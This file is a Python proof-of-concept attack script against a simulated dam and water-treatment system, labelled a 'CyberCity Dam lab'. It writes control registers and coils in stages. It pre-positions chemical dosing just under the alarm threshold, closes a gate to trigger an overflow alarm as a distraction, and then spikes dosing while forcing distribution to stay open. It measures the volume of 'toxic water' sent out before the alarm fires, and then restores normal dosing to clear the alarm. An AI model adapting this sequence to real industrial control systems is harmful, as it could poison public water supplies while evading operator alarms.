#!/usr/bin/env python3
import argparse
import time

from dam_lib import DamClient, reset_system

GATE_REG = 3
DOSING_REG = 4
OUTFLOW_REG = 2
LEVEL_REG = 0
OVERFLOW_COIL = 4
CHEM_COIL = 5
DISTRIBUTION_COIL = 3
DOSING_NOMINAL = 250


def snapshot(client, label):
    regs = client.read_regs(0, 9)
    coils = client.read_coils(0, 9)
    print(f"[{label}] level={regs[LEVEL_REG]} outflow={regs[OUTFLOW_REG]} "
          f"level_alarm={int(coils[OVERFLOW_COIL])} chemical_alarm={int(coils[CHEM_COIL])}")
    return regs, coils


def phase_preposition(client, hold=15):
    print("\n=== Phase 1 : pre-positioning (dosing just below the threshold) ===")
    client.write_reg(DOSING_REG, 790)
    t0 = time.monotonic()
    while time.monotonic() - t0 < hold:
        alarm = client.read_coil(CHEM_COIL)
        print(f"  t={time.monotonic()-t0:4.0f}s  chemical_alarm={int(alarm)} (expected 0)")
        time.sleep(3)
    print("  -> water held at the high limit without triggering an alarm.")


def phase_diversion(client, wait=60):
    print("\n=== Phase 2 : diversion (valve closure -> overflow) ===")
    client.write_reg(GATE_REG, 0)
    t0 = time.monotonic()
    while time.monotonic() - t0 < wait:
        level = client.read_reg(LEVEL_REG)
        alarm = client.read_coil(OVERFLOW_COIL)
        print(f"  t={time.monotonic()-t0:4.0f}s  level={level}  level_alarm={int(alarm)}")
        if alarm:
            print("  -> overflow alarm triggered: operator attention drawn.")
            return
        time.sleep(3)
    print("  -> timeout without overflow.")


def phase_strike(client, duration, dose_max, poll=1.0):
    print("\n=== Phase 3 : chemical strike + forced hold of the distribution ===")
    client.write_reg(DOSING_REG, dose_max)
    t0 = time.monotonic()
    alarm_time = None
    distributed = 0.0
    prev_t = t0
    while time.monotonic() - t0 < duration:
        now = time.monotonic()
        client.write_coil(DISTRIBUTION_COIL, True)
        outflow = client.read_reg(OUTFLOW_REG)
        alarm = client.read_coil(CHEM_COIL)
        dt = now - prev_t
        distributed += (outflow / 100.0) * dt
        prev_t = now
        if alarm and alarm_time is None:
            alarm_time = now - t0
            print(f"  [!] chemical alarm triggered at t={alarm_time:.1f}s "
                  f"(toxic water has been flowing out since the start of the strike)")
        print(f"  t={now-t0:4.1f}s  outflow={outflow}  "
              f"distributed_volume~={distributed:8.1f}  chemical_alarm={int(alarm)}")
        time.sleep(poll)
    print(f"  -> end of strike. Delay until alarm : "
          f"{alarm_time:.1f}s" if alarm_time else "  -> alarm not triggered")
    print(f"  -> distributed volume (proxy) during the toxic window : ~{distributed:.0f}")
    return alarm_time, distributed


def phase_cleanup(client, watch=30):
    print("\n=== Phase 4 : cleanup (return to nominal dosing) ===")
    client.write_reg(DOSING_REG, DOSING_NOMINAL)
    t0 = time.monotonic()
    while time.monotonic() - t0 < watch:
        alarm = client.read_coil(CHEM_COIL)
        print(f"  t={time.monotonic()-t0:4.0f}s  chemical_alarm={int(alarm)}")
        if not alarm:
            print(f"  -> alarm cleared on its own at t={time.monotonic()-t0:.0f}s : instantaneous state is clean again.")
            return
        time.sleep(3)
    print("  -> alarm still active at the end of the observation window.")


def main():
    parser = argparse.ArgumentParser(description="Orchestrated worst-case PoC (CyberCity Dam lab)")
    parser.add_argument("--preposition", action="store_true", help="phase 1 low-and-slow")
    parser.add_argument("--diversion", action="store_true",
                        help="phase 2 (cuts the outflow, to validate)")
    parser.add_argument("--strike", type=int, default=30, help="strike duration (s)")
    parser.add_argument("--dose-max", type=int, default=5000, help="max dosing setpoint (raw)")
    parser.add_argument("--final-reset", action="store_true",
                        help="reset the lab at the end of the scenario")
    args = parser.parse_args()

    with DamClient() as client:
        print("=== Phase 0 : baseline ===")
        reset_system()
        snapshot(client, "baseline")

        if args.preposition:
            phase_preposition(client)
        if args.diversion:
            phase_diversion(client)

        alarm_time, distributed = phase_strike(client, args.strike, args.dose_max)
        phase_cleanup(client)

        print("\n=== Report ===")
        print(f"  Chemical alarm delay from the start of the strike : "
              f"{alarm_time:.1f}s" if alarm_time else "  Chemical alarm not triggered")
        print(f"  Distributed volume (proxy) in toxic state : ~{distributed:.0f}")
        print("  Point of no return : the water distributed during the strike is unrecoverable,")
        print("  regardless of the reset or the alarm clearing.")

        if args.final_reset:
            reset_system()
            print("\n[*] Lab reset.")
        else:
            print("\n[*] Lab left as-is (post-cleanup). Manual reset : "
                  "curl -X POST http://localhost:8000/api/reset")


if __name__ == "__main__":
    main()
